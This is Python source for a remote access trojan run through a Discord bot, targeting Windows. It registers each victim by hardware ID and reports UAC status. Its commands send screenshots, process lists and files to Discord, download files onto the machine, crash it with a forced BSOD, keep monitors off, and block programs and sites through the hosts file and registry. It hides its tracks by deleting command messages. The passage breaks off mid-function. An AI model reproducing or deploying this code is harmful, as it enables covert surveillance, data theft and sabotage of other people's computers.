import discord
from discord.ext import commands
import subprocess
import re
import uuid
import datetime
import ctypes
import mss
import os
from PIL import Image
import io
import psutil
import pyttsx3
import aiohttp
from bs4 import BeautifulSoup
import urllib.parse
import asyncio
import winreg

# Global variable to store the working directory (defaults to script's directory)
working_directory = os.path.dirname(os.path.abspath(__file__))

# Global dictionaries to track pending uploads and blacklist
pending_upload = {}  # For regular file uploads
pending_mediafire_upload = {}  # For MediaFire link uploads
blacklist = {"websites": set(), "programs": set()}  # Track blacklisted websites and programs

# Global variable to track monitor off task
monitor_off_task = None

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception as e:
        print(f"Error checking admin status: {e}")
        return False

def get_smbios_uuid():
    def try_query(query, description):
        try:
            result = subprocess.check_output(
                ["powershell.exe", query],
                stderr=subprocess.STDOUT
            ).decode("utf-8").strip()
            print(f"Raw {description}: {result}")
            if result:
                print(f"Using {description}: {result}")
                return result
            else:
                print(f"{description} is empty")
            return None
        except subprocess.CalledProcessError as e:
            print(f"Error querying {description}: {e.output.decode('utf-8').strip()}")
            return None
        except Exception as e:
            print(f"Unexpected error querying {description}: {e}")
            return None

    queries = [
        ("(Get-WmiObject -Class Win32_ComputerSystemProduct).UUID", "Win32_ComputerSystemProduct UUID"),
        ("(Get-WmiObject -Class Win32_BIOS).SerialNumber", "Win32_BIOS SerialNumber")
    ]

    for query, description in queries:
        uuid_result = try_query(query, description)
        if uuid_result:
            return uuid_result

    fallback_uuid = "00000000-0000-0000-0000-000000000000"
    print(f"No valid SMBIOS UUID found. Using fallback UUID: {fallback_uuid}")
    return fallback_uuid

async def keep_monitors_off():
    """Background task to repeatedly send monitor off signal."""
    while True:
        try:
            ctypes.windll.user32.SendMessageW(
                0xFFFF,  # HWND_BROADCAST
                0x0112,  # WM_SYSCOMMAND
                0xF170,  # SC_MONITORPOWER
                -1       # Monitor off
            )
            print("Sent monitor off signal")
        except Exception as e:
            print(f"Error sending monitor off signal: {e}")
        await asyncio.sleep(0.5)  # Repeat every 0.5 seconds

async def monitor_blacklisted_processes():
    """Background task to monitor and kill blacklisted programs."""
    while True:
        try:
            running_processes = [proc.info['name'].lower() for proc in psutil.process_iter(['name', 'pid'])]
            print(f"Running processes: {', '.join(running_processes[:10])}... (total: {len(running_processes)})")  # Log first 10 for brevity
            for proc in psutil.process_iter(['name', 'pid']):
                if proc.info['name'].lower() in [p.lower() for p in blacklist["programs"]]:
                    try:
                        proc.terminate()
                        proc.wait(timeout=3)
                        print(f"Terminated blacklisted process: {proc.info['name']} (PID: {proc.pid})")
                    except psutil.NoSuchProcess:
                        print(f"Blacklisted process {proc.info['name']} (PID: {proc.pid}) no longer exists")
                    except psutil.AccessDenied:
                        print(f"Access denied when terminating blacklisted process: {proc.info['name']} (PID: {proc.pid})")
                    except psutil.TimeoutExpired:
                        print(f"Timeout when terminating blacklisted process: {proc.info['name']} (PID: {proc.pid})")
                        proc.kill()
        except Exception as e:
            print(f"Error in process monitor: {e}")
        await asyncio.sleep(0.5)  # Check every 0.5 seconds

bot_token = "YOUR_TOKEN_HERE"
server_id = CHANNEL_ID_HERE

intents = discord.Intents.default()
intents.message_content = True
intents.guilds = True
intents.guild_messages = True

bot = commands.Bot(command_prefix=".", intents=intents)

@bot.event
async def on_ready():
    print(f"Logged in as {bot.user}")
    print(f"Intents enabled: message_content={bot.intents.message_content}, guilds={bot.intents.guilds}, guild_messages={bot.intents.guild_messages}")
    guild = bot.get_guild(server_id)
    if not guild:
        print("Guild not found")
        return

    smbios_uuid = get_smbios_uuid()
    print(f"Final SMBIOS UUID: {smbios_uuid}")
    category = discord.utils.get(guild.categories, name=smbios_uuid)
    first_run = category is None

    if first_run:
        print(f"Creating new category: {smbios_uuid}")
        category = await guild.create_category(smbios_uuid)

    channels_to_create = [
        {"name": "info", "type": discord.ChannelType.text},
        {"name": "main", "type": discord.ChannelType.text},
        {"name": "shell", "type": discord.ChannelType.text},
        {"name": "microphone", "type": discord.ChannelType.voice},
    ]

    channel_objs = []
    for ch_def in channels_to_create:
        ch = discord.utils.get(category.channels, name=ch_def["name"])
        if ch is None:
            print(f"Creating channel: {ch_def['name']}")
            if ch_def["type"] == discord.ChannelType.text:
                ch = await guild.create_text_channel(ch_def["name"], category=category)
            else:
                ch = await guild.create_voice_channel(ch_def["name"], category=category)
        else:
            print(f"Channel already exists: {ch_def['name']}")
        channel_objs.append(ch)

    start_pos = category.position + 1
    for i, ch in enumerate(channel_objs):
        await ch.edit(position=start_pos + i)
        print(f"Set position for {ch.name} to {start_pos + i}")

    main_channel = discord.utils.get(category.channels, name="main")
    if main_channel and main_channel.type == discord.ChannelType.text:
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        is_administrator = is_admin()
        message = f"```Listening on HWID {smbios_uuid} @ {timestamp}```"
        if is_administrator:
            message += " & Bypassed UAC"
        try:
            await main_channel.send(message)
            print(f"Sent message to main channel: {message}")
        except Exception as e:
            print(f"Error sending message to main channel: {e}")
    else:
        print("Main channel not found or not a text channel")

    # Start the process monitor task
    bot.loop.create_task(monitor_blacklisted_processes())
    print("Started blacklisted process monitor task")

    print("Setup complete")

@bot.event
async def on_message(message):
    if message.author == bot.user:
        return

    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(message.guild.categories, name=smbios_uuid)
    main_channel = discord.utils.get(category.channels, name="main") if category else None

    if message.channel == main_channel:
        # Handle regular file upload
        if message.author.id in pending_upload:
            if message.attachments:
                try:
                    attachment = message.attachments[0]
                    file_name = attachment.filename
                    file_path = os.path.join(working_directory, file_name)

                    async with aiohttp.ClientSession() as session:
                        async with session.get(attachment.url) as resp:
                            if resp.status == 200:
                                with open(file_path, 'wb') as f:
                                    f.write(await resp.read())
                                print(f"Downloaded file '{file_name}' to '{working_directory}'")
                                embed = discord.Embed(
                                    title="File Uploaded",
                                    color=0x1E90FF,
                                    description=f"File '{file_name}' downloaded to '{working_directory}'"
                                )
                                await message.channel.send(embed=embed)
                            else:
                                print(f"Failed to download file '{file_name}': HTTP {resp.status}")
                                embed = discord.Embed(
                                    title="File Upload Failed",
                                    color=0x1E90FF,
                                    description=f"Failed to download '{file_name}': HTTP {resp.status}"
                                )
                                await message.channel.send(embed=embed)
                except Exception as e:
                    print(f"Error downloading file: {e}")
                    embed = discord.Embed(
                        title="File Upload Failed",
                        color=0x1E90FF,
                        description=f"Error downloading file: {str(e)}"
                    )
                    await message.channel.send(embed=embed)
                finally:
                    del pending_upload[message.author.id]
                    print(f"Removed user {message.author.id} from pending uploads")
            else:
                print(f"No attachments in message from {message.author.id}")
                embed = discord.Embed(
                    title="File Upload Failed",
                    color=0x1E90FF,
                    description="No file attached. Please upload a file."
                )
                await message.channel.send(embed=embed)

        # Handle MediaFire link upload
        if message.author.id in pending_mediafire_upload:
            mediafire_url = message.content.strip()
            if not mediafire_url.startswith("https://www.mediafire.com/"):
                print(f"Invalid MediaFire URL from {message.author.id}: {mediafire_url}")
                embed = discord.Embed(
                    title="MediaFire Upload Failed",
                    color=0x1E90FF,
                    description="Invalid MediaFire URL. Please provide a valid MediaFire link."
                )
                await message.channel.send(embed=embed)
                del pending_mediafire_upload[message.author.id]
                print(f"Removed user {message.author.id} from pending MediaFire uploads")
                return

            try:
                async with aiohttp.ClientSession() as session:
                    # Fetch the MediaFire page to find the direct download link
                    print("WARNING: Disabling SSL verification for MediaFire download (security risk)")
                    async with session.get(mediafire_url, ssl=False) as resp:
                        if resp.status != 200:
                            print(f"Failed to fetch MediaFire page: HTTP {resp.status}")
                            embed = discord.Embed(
                                title="MediaFire Upload Failed",
                                color=0x1E90FF,
                                description=f"Failed to fetch MediaFire page: HTTP {resp.status}"
                            )
                            await message.channel.send(embed=embed)
                            del pending_mediafire_upload[message.author.id]
                            return

                        html_content = await resp.text()
                        soup = BeautifulSoup(html_content, 'html.parser')
                        download_button = soup.find('a', id='downloadButton')
                        if not download_button or 'href' not in download_button.attrs:
                            print(f"No download link found on MediaFire page: {mediafire_url}")
                            embed = discord.Embed(
                                title="MediaFire Upload Failed",
                                color=0x1E90FF,
                                description="Could not find download link on MediaFire page."
                            )
                            await message.channel.send(embed=embed)
                            del pending_mediafire_upload[message.author.id]
                            return

                        download_url = download_button['href']
                        # Extract filename from URL or page metadata
                        file_name = urllib.parse.unquote(os.path.basename(download_url))
                        if not file_name:
                            # Fallback to title or generate a generic name
                            title_tag = soup.find('title')
                            file_name = (title_tag.text.replace('MediaFire', '').strip() or 'downloaded_file') + '.bin'
                        file_name = ''.join(c for c in file_name if c.isalnum() or c in ('.', '_', '-'))
                        file_path = os.path.join(working_directory, file_name)

                        # Download the file
                        async with session.get(download_url, ssl=False) as file_resp:
                            if file_resp.status == 200:
                                with open(file_path, 'wb') as f:
                                    f.write(await file_resp.read())
                                print(f"Downloaded MediaFire file '{file_name}' to '{working_directory}'")
                                embed = discord.Embed(
                                    title="MediaFire File Uploaded",
                                    color=0x1E90FF,
                                    description=f"File '{file_name}' downloaded to '{working_directory}'"
                                )
                                await message.channel.send(embed=embed)
                            else:
                                print(f"Failed to download MediaFire file '{file_name}': HTTP {file_resp.status}")
                                embed = discord.Embed(
                                    title="MediaFire Upload Failed",
                                    color=0x1E90FF,
                                    description=f"Failed to download file: HTTP {file_resp.status}"
                                )
                                await message.channel.send(embed=embed)

            except Exception as e:
                print(f"Error downloading MediaFire file: {e}")
                embed = discord.Embed(
                    title="MediaFire Upload Failed",
                    color=0x1E90FF,
                    description=f"Error downloading MediaFire file: {str(e)}"
                )
                await message.channel.send(embed=embed)
            finally:
                del pending_mediafire_upload[message.author.id]
                print(f"Removed user {message.author.id} from pending MediaFire uploads")

    await bot.process_commands(message)

@bot.command()
async def ss(ctx):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .ss ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        with mss.mss() as sct:
            monitor = sct.monitors[0]
            print(f"Capturing screenshot with dimensions: {monitor['width']}x{monitor['height']}")
            screenshot = sct.grab(monitor)
            img = Image.frombytes("RGB", (screenshot.width, screenshot.height), screenshot.rgb)
            temp_file = "temp_screenshot.png"
            img.save(temp_file, format="PNG")
        
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        embed = discord.Embed(
            title=f"Screenshot Taken - {timestamp}",
            color=0x1E90FF
        )
        
        file = discord.File(temp_file, filename="screenshot.png")
        embed.set_image(url="attachment://screenshot.png")
        
        await ctx.send(embed=embed, file=file)
        print(f"Screenshot sent to channel {ctx.channel.name}")
        
        try:
            os.remove(temp_file)
            print(f"Deleted temporary screenshot file: {temp_file}")
        except Exception as e:
            print(f"Error deleting temporary screenshot file: {e}")
            
    except Exception as e:
        print(f"Error in .ss command: {e}")
        await ctx.send(f"Error taking screenshot: {str(e)}")

@bot.command()
async def lp(ctx):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .lp ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        processes = set(proc.info['name'] for proc in psutil.process_iter(['name']))
        processes = sorted(processes, key=str.lower)
        
        temp_file = "processes.txt"
        with open(temp_file, "w", encoding="utf-8") as f:
            for proc in processes:
                f.write(f"{proc}\n")
        print(f"Saved process list to {temp_file}")
        
        embed = discord.Embed(
            title="Task List Grabbed",
            color=0x1E90FF
        )
        
        file = discord.File(temp_file, filename="processes.txt")
        
        await ctx.send(embed=embed, file=file)
        print(f"Process list sent to channel {ctx.channel.name}")
        
        try:
            os.remove(temp_file)
            print(f"Deleted temporary file: {temp_file}")
        except Exception as e:
            print(f"Error deleting temporary file: {e}")
            
    except Exception as e:
        print(f"Error in .lp command: {e}")
        await ctx.send(f"Error retrieving process list: {str(e)}")

@bot.command()
async def kill(ctx, process_name: str):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .kill ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="Process Termination Attempted",
            color=0x1E90FF
        )
        
        found = False
        for proc in psutil.process_iter(['name']):
            if proc.info['name'].lower() == process_name.lower():
                try:
                    proc.terminate()
                    proc.wait(timeout=3)
                    found = True
                    print(f"Terminated process: {proc.info['name']} (PID: {proc.pid})")
                except psutil.NoSuchProcess:
                    print(f"Process {proc.info['name']} (PID: {proc.pid}) no longer exists")
                except psutil.AccessDenied:
                    print(f"Access denied when terminating process: {proc.info['name']} (PID: {proc.pid})")
                except psutil.TimeoutExpired:
                    print(f"Timeout when terminating process: {proc.info['name']} (PID: {proc.pid})")
                    proc.kill()
        
        if found:
            embed.description = f"Attempted to terminate {process_name}."
        else:
            embed.description = f"No process named {process_name} found."
        
        await ctx.send(embed=embed)
        print(f"Sent termination response for {process_name} to channel {ctx.channel.name}")
            
    except Exception as e:
        print(f"Error in .kill command: {e}")
        embed = discord.Embed(
            title="Process Termination Attempted",
            color=0x1E90FF
        )
        embed.description = f"Error terminating {process_name}: {str(e)}"
        await ctx.send(embed=embed)

@bot.command()
async def tts(ctx, *, message: str):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .tts ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="TTS Message Played",
            color=0x1E90FF,
            description=f"Played TTS message: {message}"
        )

        try:
            engine = pyttsx3.init()
            print("TTS engine initialized successfully")
        except Exception as e:
            print(f"Error initializing TTS engine: {e}")
            embed.description = f"Error initializing TTS: {str(e)}"
            await ctx.send(embed=embed)
            return

        try:
            engine.say(message)
            engine.runAndWait()
            print(f"Played TTS audio on device: {message}")
        except Exception as e:
            print(f"Error playing TTS audio: {e}")
            embed.description = f"Error playing TTS message: {str(e)}"
            await ctx.send(embed=embed)
            return

        await ctx.send(embed=embed)
        print(f"Sent TTS confirmation to channel {ctx.channel.name}")

    except Exception as e:
        print(f"Error in .tts command: {e}")
        embed = discord.Embed(
            title="TTS Message Played",
            color=0x1E90FF,
            description=f"Error processing TTS message: {str(e)}"
        )
        await ctx.send(embed=embed)

@bot.command()
async def ping(ctx):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .ping ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="Ping Results",
            color=0x1E90FF
        )

        target = "8.8.8.8"
        ping_count = 4
        ping_times = []

        try:
            result = subprocess.check_output(
                ["ping", target, "-n", str(ping_count)],
                stderr=subprocess.STDOUT,
                text=True
            )
            print(f"Ping output: {result}")

            for line in result.splitlines():
                if "time=" in line:
                    match = re.search(r"time=(\d+\.?\d*)ms", line)
                    if match:
                        ping_time = float(match.group(1))
                        ping_times.append(ping_time)
                        print(f"Ping to {target}: {ping_time:.2f} ms")

        except subprocess.CalledProcessError as e:
            print(f"Error during ping: {e.output}")
            embed.description = f"Error performing ping test: {e.output}"
            await ctx.send(embed=embed)
            print("Sent ping failure response to channel main")
            return

        if not ping_times:
            embed.description = "All ping attempts timed out or failed."
            await ctx.send(embed=embed)
            print("Sent ping failure response to channel main")
            return

        lowest_ping = min(ping_times)
        highest_ping = max(ping_times)
        average_ping = sum(ping_times) / len(ping_times)

        embed.add_field(name="Lowest Ping", value=f"{lowest_ping:.2f} ms", inline=True)
        embed.add_field(name="Highest Ping", value=f"{highest_ping:.2f} ms", inline=True)
        embed.add_field(name="Average Ping", value=f"{average_ping:.2f} ms", inline=True)

        await ctx.send(embed=embed)
        print(f"Sent ping results to channel {ctx.channel.name}: Lowest={lowest_ping:.2f} ms, Highest={highest_ping:.2f} ms, Average={average_ping:.2f} ms")

    except Exception as e:
        print(f"Error in .ping command: {e}")
        embed = discord.Embed(
            title="Ping Results",
            color=0x1E90FF,
            description=f"Error performing ping test: {str(e)}"
        )
        await ctx.send(embed=embed)

@bot.command()
async def bsod(ctx):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .bsod ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="BSoD Trigger",
            color=0x1E90FF,
            description="Attempting to trigger a BSoD…"
        )
        await ctx.send(embed=embed)
        print("Sent BSoD trigger message to channel main")

        # Trigger BSoD using RtlAdjustPrivilege and NtRaiseHardError
        try:
            privilege_id = ctypes.c_uint(19)  # SeShutdownPrivilege
            enabled = ctypes.c_bool()
            ctypes.windll.ntdll.RtlAdjustPrivilege(
                privilege_id, 1, 0, ctypes.byref(enabled)
            )

            response = ctypes.c_ulong()
            ctypes.windll.ntdll.NtRaiseHardError(
                0xC000007B, 0, 0, None, 6, ctypes.byref(response)
            )
            print("Triggered BSoD via NtRaiseHardError with SeShutdownPrivilege")
        except Exception as e:
            print(f"Error triggering BSoD: {e}")
            embed.description = f"Error triggering BSoD: {str(e)}"
            await ctx.send(embed=embed)

    except Exception as e:
        print(f"Error in .bsod command: {e}")
        embed = discord.Embed(
            title="BSoD Trigger",
            color=0x1E90FF,
            description=f"Error processing BSoD command: {str(e)}"
        )
        await ctx.send(embed=embed)

@bot.command()
async def msgbox(ctx, *, message: str):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .msgbox ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="Message Box Displayed",
            color=0x1E90FF,
            description=f"Displayed message box with: {message}"
        )

        # Display Windows message box
        try:
            ctypes.windll.user32.MessageBoxW(
                0,  # No parent window
                message,  # Message text
                "Information",  # Title
                0x40 | 0x0  # MB_OK | MB_ICONINFORMATION
            )
            print(f"Displayed message box with: {message}")
        except Exception as e:
            print(f"Error displaying message box: {e}")
            embed.description = f"Error displaying message box: {str(e)}"
            await ctx.send(embed=embed)
            return

        await ctx.send(embed=embed)
        print(f"Sent message box confirmation to channel {ctx.channel.name}")

    except Exception as e:
        print(f"Error in .msgbox command: {e}")
        embed = discord.Embed(
            title="Message Box Displayed",
            color=0x1E90FF,
            description=f"Error processing message box command: {str(e)}"
        )
        await ctx.send(embed=embed)

@bot.command()
async def cd(ctx, *, directory: str):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .cd ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="Directory Changed",
            color=0x1E90FF
        )

        # Resolve the directory path relative to the script's directory
        try:
            global working_directory
            new_directory = os.path.abspath(os.path.join(os.path.dirname(__file__), directory))
            if os.path.isdir(new_directory):
                working_directory = new_directory
                embed.description = f"Working directory changed to: {working_directory}"
                print(f"Changed working directory to: {working_directory}")
            else:
                embed.description = f"Error: Directory '{directory}' does not exist."
                print(f"Error: Directory '{new_directory}' does not exist")
                await ctx.send(embed=embed)
                return
        except Exception as e:
            print(f"Error changing directory: {e}")
            embed.description = f"Error changing directory to '{directory}': {str(e)}"
            await ctx.send(embed=embed)
            return

        await ctx.send(embed=embed)
        print(f"Sent directory change confirmation to channel {ctx.channel.name}")

    except Exception as e:
        print(f"Error in .cd command: {e}")
        embed = discord.Embed(
            title="Directory Changed",
            color=0x1E90FF,
            description=f"Error processing directory change command: {str(e)}"
        )
        await ctx.send(embed=embed)

@bot.command()
async def dir(ctx):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .dir ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="Directory Contents",
            color=0x1E90FF
        )

        # List contents of the current working directory
        try:
            dir_contents = os.listdir(working_directory)
            if not dir_contents:
                embed.description = f"Directory '{working_directory}' is empty."
                print(f"Directory '{working_directory}' is empty")
            else:
                content_list = []
                for item in dir_contents:
                    item_path = os.path.join(working_directory, item)
                    item_type = "Dir" if os.path.isdir(item_path) else "File"
                    content_list.append(f"{item} ({item_type})")
                embed.description = f"Contents of '{working_directory}':\n" + "\n".join(content_list)
                print(f"Listed contents of directory: {working_directory}")
        except Exception as e:
            print(f"Error listing directory contents: {e}")
            embed.description = f"Error listing contents of '{working_directory}': {str(e)}"
            await ctx.send(embed=embed)
            return

        await ctx.send(embed=embed)
        print(f"Sent directory contents to channel {ctx.channel.name}")

    except Exception as e:
        print(f"Error in .dir command: {e}")
        embed = discord.Embed(
            title="Directory Contents",
            color=0x1E90FF,
            description=f"Error processing directory listing command: {str(e)}"
        )
        await ctx.send(embed=embed)

@bot.command()
async def upload(ctx, arg: str = None):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .upload ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        if arg and arg.lower() == "mediafire":
            embed = discord.Embed(
                title="MediaFire File Upload",
                color=0x1E90FF,
                description="Please send the MediaFire link of the file you wish to upload."
            )
            await ctx.send(embed=embed)
            print(f"Sent MediaFire upload prompt to channel {ctx.channel.name}")

            # Add user to pending MediaFire uploads
            pending_mediafire_upload[ctx.author.id] = True
            print(f"Added user {ctx.author.id} to pending MediaFire uploads")
        else:
            embed = discord.Embed(
                title="File Upload",
                color=0x1E90FF,
                description="Please upload the file you wish to upload."
            )
            await ctx.send(embed=embed)
            print(f"Sent file upload prompt to channel {ctx.channel.name}")

            # Add user to pending file uploads
            pending_upload[ctx.author.id] = True
            print(f"Added user {ctx.author.id} to pending uploads")

    except Exception as e:
        print(f"Error in .upload command: {e}")
        embed = discord.Embed(
            title="Upload Failed",
            color=0x1E90FF,
            description=f"Error processing upload command: {str(e)}"
        )
        await ctx.send(embed=embed)

@bot.command()
async def download(ctx, *, file_name: str):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .download ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="File Download",
            color=0x1E90FF
        )

        # Check if the file exists in the working directory
        file_path = os.path.join(working_directory, file_name)
        if not os.path.isfile(file_path):
            embed.description = f"Error: File '{file_name}' not found in '{working_directory}'."
            print(f"Error: File '{file_path}' not found")
            await ctx.send(embed=embed)
            return

        # Send the file
        try:
            file = discord.File(file_path, filename=file_name)
            embed.description = f"Sent file '{file_name}' from '{working_directory}'."
            await ctx.send(embed=embed, file=file)
            print(f"Sent file '{file_name}' to channel {ctx.channel.name}")
        except Exception as e:
            print(f"Error sending file '{file_name}': {e}")
            embed.description = f"Error sending file '{file_name}': {str(e)}"
            await ctx.send(embed=embed)
            return

    except Exception as e:
        print(f"Error in .download command: {e}")
        embed = discord.Embed(
            title="File Download",
            color=0x1E90FF,
            description=f"Error processing download command: {str(e)}"
        )
        await ctx.send(embed=embed)

@bot.command()
async def monitors(ctx, state: str):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .monitors ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="Monitor Control",
            color=0x1E90FF
        )

        global monitor_off_task
        state = state.lower()
        if state not in ("on", "off"):
            embed.description = f"Error: Invalid argument '{state}'. Use 'on' or 'off'."
            print(f"Invalid .monitors argument: {state}")
            await ctx.send(embed=embed)
            return

        if state == "on":
            # Cancel any existing monitor off task
            if monitor_off_task is not None:
                monitor_off_task.cancel()
                monitor_off_task = None
                print("Cancelled monitor off task")
            # Turn monitors on
            try:
                ctypes.windll.user32.SendMessageW(
                    0xFFFF,  # HWND_BROADCAST
                    0x0112,  # WM_SYSCOMMAND
                    0xF170,  # SC_MONITORPOWER
                    1        # Monitor on
                )
                embed.description = "Monitors turned on."
                print("Sent monitor on signal")
            except Exception as e:
                embed.description = f"Error turning monitors on: {str(e)}"
                print(f"Error sending monitor on signal: {e}")
                await ctx.send(embed=embed)
                return
        else:  # state == "off"
            # Start background task to keep monitors off
            if monitor_off_task is None or monitor_off_task.done():
                monitor_off_task = bot.loop.create_task(keep_monitors_off())
                print("Started monitor off task")
            # Initial monitor off signal
            try:
                ctypes.windll.user32.SendMessageW(
                    0xFFFF,  # HWND_BROADCAST
                    0x0112,  # WM_SYSCOMMAND
                    0xF170,  # SC_MONITORPOWER
                    -1       # Monitor off
                )
                embed.description = "Monitors turned off. Manual reactivation disabled until '.monitors on'."
                print("Sent initial monitor off signal")
            except Exception as e:
                embed.description = f"Error turning monitors off: {str(e)}"
                print(f"Error sending monitor off signal: {e}")
                if monitor_off_task is not None:
                    monitor_off_task.cancel()
                    monitor_off_task = None
                    print("Cancelled monitor off task due to error")
                await ctx.send(embed=embed)
                return

        await ctx.send(embed=embed)
        print(f"Sent monitor {state} confirmation to channel {ctx.channel.name}")

    except Exception as e:
        print(f"Error in .monitors command: {e}")
        embed = discord.Embed(
            title="Monitor Control",
            color=0x1E90FF,
            description=f"Error processing monitor command: {str(e)}"
        )
        await ctx.send(embed=embed)

@bot.command()
async def bl(ctx, *, target: str):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .bl ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="Blacklist",
            color=0x1E90FF
        )

        # Check if the target is a program (ends with .exe or already blacklisted as program)
        is_program = target.lower().endswith('.exe') or target in blacklist["programs"]
        print(f"Checking target '{target}': is_program={is_program}")

        # Check if the target is a website (starts with http:// or https:// and matches domain pattern)
        domain_pattern = re.compile(r'^(https?://)([a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,}$')
        is_domain = bool(domain_pattern.match(target))
        print(f"Checking target '{target}': is_domain={is_domain} (matches http:// or https://)")

        if not is_domain and not is_program:
            embed.description = f"Error: '{target}' is not a valid website (e.g., https://example.com) or program (e.g., notepad.exe)."
            print(f"Invalid blacklist target: {target}")
            await ctx.send(embed=embed)
            return

        if is_domain:
            # Extract domain without protocol for hosts file
            domain = target.split('://')[1]
            # Blacklist website by appending to hosts file
            hosts_path = r"C:\Windows\System32\drivers\etc\hosts"
            try:
                with open(hosts_path, "a", encoding="utf-8") as f:
                    f.write(f"\n127.0.0.1 {domain}")
                blacklist["websites"].add(domain)
                embed.description = f"Website '{domain}' blacklisted."
                print(f"Blacklisted website '{domain}' in hosts file")
            except PermissionError:
                embed.description = f"Error: Permission denied when modifying hosts file. Run as administrator."
                print(f"Permission denied when modifying hosts file for '{domain}'")
                await ctx.send(embed=embed)
                return
            except Exception as e:
                embed.description = f"Error blacklisting website '{domain}': {str(e)}"
                print(f"Error blacklisting website '{domain}': {e}")
                await ctx.send(embed=embed)
                return
        else:
            # Check if the program is currently running
            running_processes = [proc.info['name'].lower() for proc in psutil.process_iter(['name'])]
            program_found = target.lower() in running_processes
            print(f"Program '{target}' running: {program_found}")

            # Blacklist program by modifying registry
            try:
                # Open the Image File Execution Options key
                key_path = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options"
